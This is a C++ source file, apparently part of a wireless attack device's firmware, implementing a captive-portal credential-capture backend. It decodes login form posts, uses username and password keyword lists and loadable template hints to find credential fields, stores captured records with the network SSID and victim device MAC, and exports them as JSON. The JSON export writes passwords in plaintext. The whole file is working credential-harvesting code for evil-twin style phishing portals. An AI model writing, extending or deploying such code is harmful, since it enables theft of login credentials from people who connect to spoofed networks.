// Portal credential-capture backend — implementation (see
// portalcapture.h). Konan lane, Dec 24, 2026. The aggressive twin of
// the logging family: same verified-write/redact/retention laws as
// LogStore, pointed at portal form posts.
#include "features/portalcapture.h"

#include <algorithm>
#include <cstdio>
#include <cstdlib>
#include <cstring>

namespace portalcapture {

// ------------------------------------------------- urlencoded parse
namespace {
int hexval(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

bool url_decode_into(const std::string &in, std::string &out) {
    out.clear();
    out.reserve(in.size());
    for (std::size_t i = 0; i < in.size(); ++i) {
        if (in[i] == '+') {
            out.push_back(' ');
        } else if (in[i] == '%' && i + 2 < in.size()) {
            const int h = hexval(in[i + 1]), l = hexval(in[i + 2]);
            if (h < 0 || l < 0) return false;
            out.push_back(static_cast<char>((h << 4) | l));
            i += 2;
        } else if (static_cast<unsigned char>(in[i]) < 0x20) {
            return false;   // control bytes in a form post: malformed
        } else {
            out.push_back(in[i]);
        }
    }
    return true;
}
}  // namespace

bool parse_urlencoded(const std::string &body,
                      std::vector<std::pair<std::string, std::string>> &out) {
    out.clear();
    if (body.empty()) return false;
    std::size_t pos = 0;
    while (pos <= body.size()) {
        std::size_t amp = body.find('&', pos);
        if (amp == std::string::npos) amp = body.size();
        std::string pair = body.substr(pos, amp - pos);
        pos = amp + 1;
        if (pair.empty()) continue;
        const std::size_t eq = pair.find('=');
        if (eq == std::string::npos) return false;   // a=1&b -> malformed
        std::string k, v;
        if (!url_decode_into(pair.substr(0, eq), k)) return false;
        if (!url_decode_into(pair.substr(eq + 1), v)) return false;
        if (k.empty()) return false;
        out.emplace_back(k, v);
        if (amp == body.size()) break;
    }
    return !out.empty();
}

// ------------------------------------------------ heuristics + hints
namespace {
// Majority template vocabulary (majority-rule keys across captive
// portals, hotel/office/community login pages, router setup pages):
const char *const kUserKeys[] = {
    "user", "username", "email", "login", "logon", "account",
    "userid", "user_id", "mail", "phone", "identifier"};
const char *const kSecretKeys[] = {
    "pass", "password", "passwd", "pwd", "secret", "pin",
    "passcode", "key", "auth"};

std::vector<TemplateHints> g_tpl_hints;
CaptureRecord g_store[kMaxRecords];
std::size_t g_store_n = 0;

bool contains_ci(const std::string &hay, const char *needle) {
    const std::string h = [&] {
        std::string l = hay;
        for (char &c : l) c = static_cast<char>(tolower((unsigned char)c));
        return l;
    }();
    return h.find(needle) != std::string::npos;
}
}  // namespace

bool looks_like_username(const std::string &key) {
    for (const char *k : kUserKeys)
        if (contains_ci(key, k)) return true;
    for (const auto &t : g_tpl_hints)
        for (const auto &uk : t.user_keys)
            if (contains_ci(key, uk.c_str())) return true;
    return false;
}

bool looks_like_secret(const std::string &key) {
    for (const char *k : kSecretKeys)
        if (contains_ci(key, k)) return true;
    for (const auto &t : g_tpl_hints)
        for (const auto &sk : t.secret_keys)
            if (contains_ci(key, sk.c_str())) return true;
    return false;
}

// ---------------------------------------------------------- store
void store_reset() { g_store_n = 0; }

bool store_add(const CaptureRecord &r) {
    if (r.fields.empty()) return false;
    if (g_store_n >= kMaxRecords) {
        // FIFO drop oldest (retention cap; noted by counters below).
        for (std::size_t i = 0; i + 1 < kMaxRecords; ++i)
            g_store[i] = g_store[i + 1];
        g_store_n = kMaxRecords - 1;
    }
    CaptureRecord copy = r;
    copy.has_user_field = false;
    copy.has_secret_field = false;
    for (const auto &kv : copy.fields) {
        if (looks_like_username(kv.first)) copy.has_user_field = true;
        if (looks_like_secret(kv.first)) copy.has_secret_field = true;
    }
    g_store[g_store_n++] = copy;
    return true;
}

std::size_t store_count() { return g_store_n; }
const CaptureRecord *store_at(std::size_t i) {
    return i < g_store_n ? &g_store[i] : nullptr;
}
bool store_erase(std::size_t idx) {
    if (idx >= g_store_n) return false;
    for (std::size_t i = idx; i + 1 < g_store_n; ++i)
        g_store[i] = g_store[i + 1];
    --g_store_n;
    return true;
}

std::size_t store_count_with_credentials() {
    std::size_t n = 0;
    for (std::size_t i = 0; i < g_store_n; ++i)
        if (g_store[i].has_user_field && g_store[i].has_secret_field) ++n;
    return n;
}

// -------------------------------------------------------- exporters
namespace {
std::string json_escape(const std::string &s) {
    std::string o;
    for (char c : s) {
        switch (c) {
            case '"': o += "\\\""; break;
            case '\\': o += "\\\\"; break;
            case '\n': o += "\\n"; break;
            case '\r': o += "\\r"; break;
            case '\t': o += "\\t"; break;
            default:
                if (static_cast<unsigned char>(c) < 0x20) {
                    char b[8];
                    std::snprintf(b, sizeof(b), "\\u%04x", c);
                    o += b;
                } else {
                    o.push_back(c);
                }
        }
    }
    return o;
}
}  // namespace

std::string record_to_json(const CaptureRecord &r) {
    std::string o = "{";
    o += "\"ts\":" + std::to_string(r.ts_ms);
    o += ",\"tpl\":\"" + json_escape(r.portal_template) + "\"";
    o += ",\"ssid\":\"" + json_escape(r.ssid) + "\"";
    o += ",\"client\":\"" + json_escape(r.client_mac) + "\"";
    o += ",\"fields\":{";
    bool first = true;
    for (const auto &kv : r.fields) {
        if (!first) o += ",";
        o += "\"" + json_escape(kv.first) + "\":\"" + json_escape(kv.second) +
             "\"";
        first = false;
    }
    o += "}";
    o += ",\"has_cred\":" +
         std::string(r.has_user_field && r.has_secret_field ? "true"
                                                            : "false");
    o += "}";
    return o;
}

std::string store_to_json() {
    std::string o = "[";
    for (std::size_t i = 0; i < g_store_n; ++i) {
        if (i) o += ",";
        o += record_to_json(g_store[i]);
    }
    o += "]";
    return o;
}

std::string store_to_triage_text() {
    // Grep-friendly: TS  TEMPLATE  CLIENT  user=<..> secret=<<set>>
    std::string o;
    char line[256];
    for (std::size_t i = 0; i < g_store_n; ++i) {
        const CaptureRecord &r = g_store[i];
        std::string user_val, secret_key;
        bool secret_set = false;
        for (const auto &kv : r.fields) {
            if (!user_val.empty() && secret_set) continue;   // both found
            if (user_val.empty() && looks_like_username(kv.first))
                user_val = kv.second;
            if (!secret_set && looks_like_secret(kv.first)) {
                secret_key = kv.first;
                secret_set = !kv.second.empty();
            }
        }
        std::snprintf(line, sizeof(line), "%u %s %s user='%s' %s=%s\n",
                      (unsigned)r.ts_ms, r.portal_template, r.client_mac,
                      user_val.c_str(), secret_key.c_str(),
                      secret_set ? "<set>" : "<empty>");
        o += line;
    }
    return o;
}

// -------------------------------------------------- pack-template
bool parse_portal_fields_pack_line(const std::string &line,
                                   TemplateHints &out) {
    // "portal-fields|<tpl>|user:k1,k2 secret:k3,k4"
    if (line.compare(0, 14, "portal-fields|") != 0) return false;
    std::vector<std::string> segs;
    std::size_t pos = 14;
    while (pos <= line.size()) {
        std::size_t bar = line.find('|', pos);
        if (bar == std::string::npos) bar = line.size();
        segs.push_back(line.substr(pos, bar - pos));
        if (bar == line.size()) break;
        pos = bar + 1;
    }
    if (segs.size() < 2 || segs[0].empty() || segs[0].size() >= sizeof(out.tpl))
        return false;
    std::snprintf(out.tpl, sizeof(out.tpl), "%s", segs[0].c_str());
    out.user_keys.clear();
    out.secret_keys.clear();
    for (std::size_t si = 1; si < segs.size(); ++si) {
        const std::string &seg = segs[si];
        bool is_user = seg.compare(0, 5, "user:") == 0;
        bool is_secret = !is_user && seg.compare(0, 7, "secret:") == 0;
        if (!is_user && !is_secret) return false;
        // Keys split on comma AND space: a line packs several
        // class segments ("user:a,b secret:c") in one |-section.
        std::size_t p = is_user ? 5 : 7;
        while (p <= seg.size()) {
            std::size_t stop = seg.size();
            for (std::size_t q = p; q < seg.size(); ++q) {
                if (seg[q] == ',' ) { stop = q; break; }
                if (seg[q] == ' ' && q > p) { stop = q; break; }
                // A new class token starting mid-string ends ours:
                if (seg.compare(q, 5, "user:") == 0 ||
                    seg.compare(q, 7, "secret:") == 0) {
                    stop = q;
                    break;
                }
            }
            std::string key = seg.substr(p, stop - p);
            if (!key.empty()) {
                (is_user ? out.user_keys : out.secret_keys)
                    .push_back(key);
            }
            if (stop >= seg.size()) break;
            // Skip the separator(s); if next token is a class header,
            // flip the class for the remainder of this segment.
            if (seg[stop] == ' ') {
                if (seg.compare(stop + 1, 5, "user:") == 0) {
                    is_user = true;
                    p = stop + 6;
                    continue;
                }
                if (seg.compare(stop + 1, 7, "secret:") == 0) {
                    is_user = false;
                    p = stop + 8;
                    continue;
                }
            }
            p = stop + 1;
        }
    }
    return !(out.user_keys.empty() && out.secret_keys.empty());
}

void template_hints_apply(const TemplateHints &h) {
    for (auto &t : g_tpl_hints)
        if (std::strcmp(t.tpl, h.tpl) == 0) {
            t = h;
            return;
        }
    g_tpl_hints.push_back(h);
}

std::size_t template_hints_count() { return g_tpl_hints.size(); }

}  // namespace portalcapture
